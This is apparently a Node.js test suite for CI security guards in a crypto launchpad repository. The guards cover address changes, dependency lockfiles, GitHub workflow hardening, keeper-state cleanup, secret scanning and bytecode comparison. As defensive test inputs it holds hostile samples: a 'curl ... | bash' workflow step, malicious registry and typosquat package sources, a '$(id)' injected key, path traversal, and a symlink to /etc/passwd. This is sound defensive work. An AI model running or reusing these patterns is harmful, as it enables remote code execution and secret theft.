import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { check, headline, RECORD, review, write } from "../address-guard.mjs";
import { checkPackage, checkTree } from "../check-dependencies.mjs";
import { cleanDirectory, cleanState } from "../check-keeper-state.mjs";
import { findSecrets } from "../check-secrets.mjs";
import { checkWorkflow } from "../check-workflows.mjs";
import { git, repoRoot, treeAtRef, workingTree } from "../lib.mjs";
import { compare } from "../verify-bytecode.mjs";

const A = "0x" + "a1".repeat(20);
const B = "0x" + "b2".repeat(20);
const EVIL = "0x" + "e7".repeat(20);

function scratchRepo() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "okpad-guard-"));
  const put = (file, text) => {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), text);
  };
  const commit = (message) => {
    git(dir, ["add", "-A"]);
    git(dir, ["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", message]);
    return git(dir, ["rev-parse", "HEAD"]).trim();
  };
  git(dir, ["init", "-q", "-b", "main"]);
  put("deployments/xlayer-196.json", JSON.stringify({ version: "1.5", chainId: 196, platformTreasury: B, contracts: { FeeRouter: A }, launchpadTokenCreationCodeSha256: "x" }));
  put("web/lib/config.ts", `export const ROUTER = "${A}";\nexport const TREASURY = "${B}";\n`);
  put("web/lib/__tests__/a.test.ts", `const x = "${EVIL}";\n`);
  put("web/next.config.ts", "export default {};\n");
  put("README.md", "hello\n");
  fs.mkdirSync(path.join(dir, ".github"), { recursive: true });
  write(workingTree(dir), dir);
  const record = JSON.parse(fs.readFileSync(path.join(dir, RECORD), "utf8"));
  put(RECORD, JSON.stringify({ ...record, sourceCommit: "1".repeat(40) }));
  return { dir, put, commit, base: commit("base") };
}
const guard = (dir, base, head) => spawnSync(process.execPath, [path.join(repoRoot, "scripts/ci/address-guard.mjs"), "--repo", dir, "--review", "--base", base, "--head", head], { encoding: "utf8", env: { ...process.env, GITHUB_OUTPUT: "", GITHUB_STEP_SUMMARY: "" } });

test("address guard: a signed-off tree passes and a quiet change gives no notice", () => {
  const r = scratchRepo();
  assert.deepEqual(check(treeAtRef(r.dir, r.base)), []);
  r.put("README.md", "changed\n");
  const head = r.commit("docs");
  assert.equal(headline(review(treeAtRef(r.dir, r.base), treeAtRef(r.dir, head))), "");
  assert.equal(guard(r.dir, r.base, head).status, 0);
});

test("address guard: a replaced, swapped, added or unprefixed address fails", () => {
  for (const text of [
    `export const ROUTER = "${EVIL}";\nexport const TREASURY = "${B}";\n`,
    `export const ROUTER = "${B}";\nexport const TREASURY = "${A}";\n`,
    `export const ROUTER = "${A}";\nexport const TREASURY = "${B}";\nconst x = "0x" + "${EVIL.slice(2)}";\n`,
  ]) {
    const r = scratchRepo();
    r.put("web/lib/config.ts", text);
    const head = r.commit("change");
    assert.equal(check(treeAtRef(r.dir, head)).length, 1);
    const run = guard(r.dir, r.base, head);
    assert.equal(run.status, 1);
    assert.match(run.stdout, /Unsigned address change/);
  }
});

test("address guard: a new file or a manifest change without the record fails, and with the record it warns", () => {
  const r = scratchRepo();
  r.put("sdk/src/new.ts", `export const X = "${EVIL}";\n`);
  assert.equal(check(treeAtRef(r.dir, r.commit("new file"))).length, 1);
  write(workingTree(r.dir), r.dir);
  const head = r.commit("signed off");
  assert.deepEqual(check(treeAtRef(r.dir, head)), []);
  const found = review(treeAtRef(r.dir, r.base), treeAtRef(r.dir, head));
  assert.ok(found.addresses.some((l) => l.includes(`NEW ${EVIL}`)));
  assert.match(headline(found), /^OWNER, READ BEFORE MERGING: .*addresses/);

  const m = scratchRepo();
  m.put("deployments/xlayer-196.json", JSON.stringify({ version: "1.5", chainId: 196, platformTreasury: EVIL, contracts: { FeeRouter: A }, launchpadTokenCreationCodeSha256: "x" }));
  assert.ok(check(treeAtRef(m.dir, m.commit("treasury"))).some((p) => p.startsWith("platformTreasury")));
});

test("address guard: headers, workflows, dependencies and transaction code are named", () => {
  const r = scratchRepo();
  r.put("web/next.config.ts", "export default { headers: 1 };\n");
  r.put(".github/workflows/x.yml", "on: push\n");
  r.put("web/package.json", "{}\n");
  r.put("web/components/Buy.tsx", "wallet.writeContract({});\n");
  const h = headline(review(treeAtRef(r.dir, r.base), treeAtRef(r.dir, r.commit("many"))));
  for (const word of ["security headers", "workflows", "dependencies", "transaction code"]) assert.ok(h.includes(word), word);
});

test("address guard: checks the merge result, so an old branch is not blamed for newer addresses on main", () => {
  const r = scratchRepo();
  git(r.dir, ["checkout", "-qb", "old"]);
  r.put("README.md", "old branch\n");
  const head = r.commit("old branch");
  git(r.dir, ["checkout", "-q", "main"]);
  r.put("sdk/src/new.ts", `export const X = "${EVIL}";\n`);
  write(workingTree(r.dir), r.dir);
  const base = r.commit("newer main");
  const run = guard(r.dir, base, head);
  assert.equal(run.status, 0, run.stderr);
  assert.doesNotMatch(run.stdout, /Owner check needed/);
});

test("address guard: a target branch that never had the record is not blocked, but deleting the record is", () => {
  const r = scratchRepo();
  git(r.dir, ["checkout", "-q", "--orphan", "develop"]);
  fs.rmSync(path.join(r.dir, RECORD));
  const develop = r.commit("develop before the record");
  r.put("README.md", "work on develop\n");
  const run = guard(r.dir, develop, r.commit("work"));
  assert.equal(run.status, 0, run.stderr);
  assert.match(run.stdout, /Addresses not checked/);

  git(r.dir, ["checkout", "-q", "main"]);
  fs.rmSync(path.join(r.dir, RECORD));
  assert.equal(guard(r.dir, r.base, r.commit("delete the record")).status, 1);
});

test("address guard: signing off a deployment sets the source commit in one command", () => {
  const r = scratchRepo();
  r.put("deployments/xlayer-196.json", JSON.stringify({ version: "1.6", chainId: 196, platformTreasury: B, contracts: { FeeRouter: EVIL }, launchpadTokenCreationCodeSha256: "y" }));
  assert.ok(check(workingTree(r.dir)).length > 0);
  const cli = (...args) => spawnSync(process.execPath, [path.join(repoRoot, "scripts/ci/address-guard.mjs"), "--repo", r.dir, ...args], { encoding: "utf8" });
  assert.equal(cli("--write", "--source-commit", "abc").status, 1);
  assert.equal(cli("--write", "--source-commit", "2".repeat(40)).status, 0);
  assert.equal(JSON.parse(fs.readFileSync(path.join(r.dir, RECORD), "utf8")).sourceCommit, "2".repeat(40));
  assert.equal(cli("--check").status, 0);
});

const pkg = { dependencies: { viem: "2.35.1" } };
const entry = { version: "2.35.1", resolved: "https://registry.npmjs.org/viem/-/viem-2.35.1.tgz", integrity: `sha512-${"A".repeat(86)}==` };
const lock = (extra = {}, root = pkg) => ({ lockfileVersion: 3, packages: { "": root, "node_modules/viem": { ...entry, ...extra } } });

test("dependency guard", () => {
  assert.deepEqual(checkPackage("web", pkg, lock()), []);
  assert.match(checkPackage("web", pkg, lock({ hasInstallScript: true }))[0], /new install script/);
  assert.match(checkPackage("web", pkg, lock({ resolved: "https://evil.example/viem-2.35.1.tgz" }))[0], /npm registry/);
  assert.match(checkPackage("web", pkg, lock({ resolved: "https://registry.npmjs.org/v1em/-/v1em-2.35.1.tgz" }))[0], /npm registry/);
  assert.match(checkPackage("web", pkg, lock({ integrity: undefined }))[0], /sha512/);
  assert.match(checkPackage("web", pkg, lock({}, { dependencies: { viem: "2.35.0" } }))[0], /does not match/);
  assert.match(checkPackage("web", pkg)[0], /missing/);
  const ranged = { dependencies: { viem: "^2.35.1" } };
  assert.match(checkPackage("web", ranged, lock({}, ranged))[0], /exact version/);
  const fromGit = { dependencies: { viem: "github:evil/viem" } };
  assert.match(checkPackage("web", fromGit, lock({}, fromGit))[0], /plain registry version/);
  assert.match(checkPackage("web", { ...pkg, scripts: { postinstall: "x" } }, lock())[0], /install hook/);
  const tree = { list: () => ["web/yarn.lock", "web/.npmrc"], has: () => true, read: () => "//registry.npmjs.org/:_authToken=abc\n" };
  assert.equal(checkTree(tree).bad.length, 2);
  assert.ok(!checkTree(tree).bad.join().includes("abc"));
});

test("workflow guard", () => {
  const sha = "a".repeat(40);
  const ok = `permissions:\n  contents: read\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@${sha} # v4\n        with:\n          persist-credentials: false\n      - run: npm ci --ignore-scripts\n`;
  const f = ".github/workflows/ci.yml";
  assert.deepEqual(checkWorkflow(f, ok), []);
  const cases = [
    [ok.replace(sha, "v4"), /not pinned/],
    [ok.replace("contents: read", "contents: write"), /write permission/],
    [ok.replace(" --ignore-scripts", ""), /ignore-scripts/],
    [ok.replace("persist-credentials: false", "fetch-depth: 1"), /persist-credentials/],
    [ok.replace(/permissions:\n.*\n/, ""), /no top-level permissions/],
    ["on: pull_request_target\n" + ok, /pull_request_target/],
    ["on: workflow_run\n" + ok, /workflow_run/],
    [ok + "      - run: |\n          echo hi\n          echo ${{ github.event.pull_request.title }}\n", /expression inside a shell script/],
    [ok + "        env:\n          K: ${{ secrets.OKPAD_KEEPER_PRIVATE_KEY }}\n", /secret OKPAD_KEEPER_PRIVATE_KEY/],
    [ok + "      - run: curl -L https://x.example/i | bash\n", /pipe a download/],
    [ok.replace("permissions:\n  contents: read", "permissions: { contents: write }"), /its own line/],
    [ok + `      - { uses: evil/action@v1 }\n`, /its own line/],
    [ok + `      - "uses": evil/action@v1\n`, /not pinned/],
    [ok + "        env:\n          K: ${{ SECRETS.okpad_keeper_private_key }}\n", /secret okpad_keeper_private_key/],
    [ok + '        env:\n          K: "a # ${{ secrets.OKPAD_KEEPER_PRIVATE_KEY }}"\n', /secret OKPAD_KEEPER_PRIVATE_KEY/],
    [ok + "    runs-on:\n      - self-hosted\n", /self-hosted/],
  ];
  for (const [text, expected] of cases) assert.match(checkWorkflow(f, text).join("\n"), expected);
});

test("workflow guard: only the production gate may write pull request reviews", () => {
  const sha = "a".repeat(40);
  const text = `permissions:\n  contents: read\n  pull-requests: write\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@${sha} # v4\n        with:\n          persist-credentials: false\n`;
  assert.deepEqual(checkWorkflow(".github/workflows/production-gate.yml", text), []);
  assert.match(checkWorkflow(".github/workflows/ci.yml", text).join("\n"), /write permission/);
});

test("workflow guard: the watcher may send alerts but never gets the wallet key, and a Dependabot action update passes", () => {
  const f = ".github/workflows/security-watch.yml";
  const step = (name) => `permissions:\n  contents: read\non:\n  push:\n    branches: [main, develop]\njobs:\n  a:\n    steps:\n      - uses: actions/cache/restore@${"b".repeat(40)} # v5.0.0\n        env:\n          X: \${{ secrets.${name} }}\n      - run: echo '{ "a": 1 }'\n`;
  assert.deepEqual(checkWorkflow(f, step("KEEPER_ALERT_WEBHOOK_URL")), []);
  assert.equal(checkWorkflow(f, step("OKPAD_KEEPER_PRIVATE_KEY")).length, 1);
});

const addr = (c) => "0x" + c.repeat(40);
const cursor = { lastBlock: "10", lastBlockHash: "0x" + "1".repeat(64), deploymentBlock: "5" };
const good = () => ({ version: 1, chainId: 196, factory: addr("A"), holders: { [addr("a")]: { ...cursor, balances: { [addr("b")]: "7" }, seen: { [addr("b")]: 1 } } }, failedPayouts: {}, tokenBackoff: {}, buybackBackoff: {}, lastRunAt: "2026-12-30T11:58:20.964Z", runs: 3 });

test("keeper state: good state is kept as it is", () => {
  const { state, dropped } = cleanState(good());
  assert.deepEqual(dropped, []);
  assert.deepEqual(state, good());
});

test("keeper state: entries that would mislead the bot are dropped", () => {
  const now = Date.parse("2026-12-30T12:00:00Z");
  const s = good();
  s.tokenBackoff[addr("c")] = { consecutiveErrors: 1, nextRetryAt: "2099-01-01T00:00:00Z", lastError: "x" };
  s.tokenBackoff[addr("d")] = { consecutiveErrors: 1, nextRetryAt: "2026-12-30T12:30:00Z", lastError: "y".repeat(9000) };
  s.holders[addr("e")] = { ...cursor, balances: { "$(id)": "1" }, seen: {} };
  s.holders["../x"] = good().holders[addr("a")];
  s.alerts = { consecutiveFailures: 1, active: { low_balance: now + 1e12, stopped: now - 5 } };
  const { state, dropped } = cleanState(s, now);
  assert.equal(dropped.length, 4);
  assert.deepEqual(Object.keys(state.tokenBackoff), [addr("d")]);
  assert.equal(state.tokenBackoff[addr("d")].lastError.length, 500);
  assert.deepEqual(Object.keys(state.holders), [addr("a")]);
  assert.deepEqual(state.alerts.active, { stopped: now - 5 });
  assert.throws(() => cleanState({ ...good(), chainId: 1 }));
});

test("keeper state: a saved pending transaction is kept through cleanup", () => {
  const s = good();
  s.pendingTx = { hash: "0x" + "ab".repeat(32), nonce: "7", label: "batchClaimFor", raw: "0x02f86c" };
  const { state, dropped } = cleanState(s);
  assert.deepEqual(dropped, []);
  assert.deepEqual(state.pendingTx, s.pendingTx);
});

test("keeper state: a malformed pending transaction is dropped", () => {
  const s = good();
  s.pendingTx = { hash: "not-a-hash", nonce: "7", label: "batchClaimFor" };
  const { state, dropped } = cleanState(s);
  assert.deepEqual(dropped, ["pendingTx"]);
  assert.equal(state.pendingTx, undefined);
});

test("keeper state: a forged start block cannot hide a token's holders", () => {
  const s = good();
  s.holders[addr("c")] = { ...cursor, deploymentBlock: "999999999999", balances: {}, seen: {} };
  s.holders[addr("d")] = { lastBlock: null, lastBlockHash: null, deploymentBlock: "999999999999", balances: {}, seen: {} };
  const { state } = cleanState(s);
  assert.equal(state.holders[addr("c")], undefined);
  assert.equal(state.holders[addr("d")].deploymentBlock, null);
});

test("keeper state: links and unknown files are refused", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "okpad-state-"));
  fs.writeFileSync(path.join(dir, "state.json"), JSON.stringify(good()));
  fs.writeFileSync(path.join(dir, "state.json.tmp"), "{half");
  assert.deepEqual(cleanDirectory(dir), []);
  fs.symlinkSync("/etc/passwd", path.join(dir, "state-v1.6.json"));
  assert.throws(() => cleanDirectory(dir), /not a regular file/);
  fs.rmSync(path.join(dir, "state-v1.6.json"));
  fs.writeFileSync(path.join(dir, "run.js"), "");
  assert.throws(() => cleanDirectory(dir), /unexpected file/);
});

test("secret check finds a wallet key and ignores anvil's", () => {
  const key = "4f3c".repeat(15) + "9b1e";
  assert.equal(findSecrets(`a\nPRIVATE_KEY=0x${key}\n`)[0].line, 2);
  assert.deepEqual(findSecrets("PRIVATE_KEY=0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"), []);
  assert.deepEqual(findSecrets(`txHash: 0x${key}`), []);
});

test("bytecode check: immutables and the metadata hash may differ, code may not", () => {
  const meta = (h) => `a2646970667358221220${h.repeat(64)}64736f6c63430008210033`;
  const zero = "0".repeat(64);
  const value = "0".repeat(24) + "ab".repeat(20);
  const artifact = { deployedBytecode: { object: `0x6001${zero}6002${zero}${meta("1")}`, immutableReferences: { 5: [{ start: 2, length: 32 }, { start: 36, length: 32 }] } } };
  const live = (v1, v2, h, op = "6001") => `0x${op}${v1}6002${v2}${meta(h)}`;
  assert.deepEqual(compare(artifact, live(value, value, "1")), { ok: true, exact: true, immutables: ["0x" + "ab".repeat(20)] });
  assert.equal(compare(artifact, live(value, value, "2")).exact, false);
  assert.match(compare(artifact, live(value, value, "1", "6009")).reason, /differs at byte 1/);
  assert.match(compare(artifact, live(value, zero, "1")).reason, /different values/);
  assert.match(compare(artifact, "0x").reason, /no code/);
});

test("the guards pass on this repository", () => {
  for (const script of ["address-guard.mjs", "check-dependencies.mjs", "check-workflows.mjs", "check-secrets.mjs"]) {
    execFileSync(process.execPath, [path.join(repoRoot, "scripts/ci", script), "--check"], { stdio: "pipe" });
  }
});
